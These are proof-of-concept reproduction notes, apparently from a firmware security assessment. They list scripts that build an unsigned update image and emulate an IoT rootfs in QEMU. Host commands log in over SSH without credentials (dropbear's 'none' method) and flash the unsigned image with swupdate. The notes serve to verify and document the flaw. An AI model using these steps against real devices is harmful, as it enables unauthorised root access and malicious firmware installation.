# B12-17 PoC / reproduction notes

- `make_unsigned.py` — builds the unsigned TLV update image (371 bytes, md5
  `bb3d58eb21a23d02e830b53458f121cf`; `unsigned_update.img` is its output):
  `python3 -I make_unsigned.py unsigned_update.img`.
- `emu_driver.py` — host-side wrapper around the IotAgentQemu live harness
  (`FamilyLiveRuntime`) that boots the unpacked rootfs and forwards guest TCP/22 to host
  loopback; `POST /run` runs a command in the guest, `GET /<file>` serves a file to the
  guest, `POST /shutdown` closes the VM. `--work` must be a short path (QEMU UNIX socket
  path limit of 108 bytes).
- `emu_guest_setup.sh` — guest-side steps (dropbear via the vendor init script, chroot with
  a synthetic `/proc/sysinfo` for swupdate). It is a consolidated transcript of the commands
  that were run individually during the verification.

Emulation run (host):

```
export PATH=$HOME/.local/go/bin:$HOME/.conda/envs/iotverify/bin:$PATH; cd ~/IotAgentQemu
~/.conda/envs/iotverify/bin/python emu_driver.py --rootfs <unpacked_rootfs> --work /tmp/b1217_emu --serve .
curl -s --data-binary '/etc/init.d/dropbear start' http://127.0.0.1:<ctl_port>/run
ssh -v -T -p <ssh_port> admin@127.0.0.1 'id'                       # authenticated using "none"
ssh -tt -p <ssh_port> root@127.0.0.1 'chroot /tmp/jail /usr/bin/swupdate -f -v /tmp/final.img'
curl -s -X POST http://127.0.0.1:<ctl_port>/shutdown
```

No credentials are needed for the SSH logins in the factory state; a non-empty password is
not accepted either, because dropbear never asks for one (`none` method).
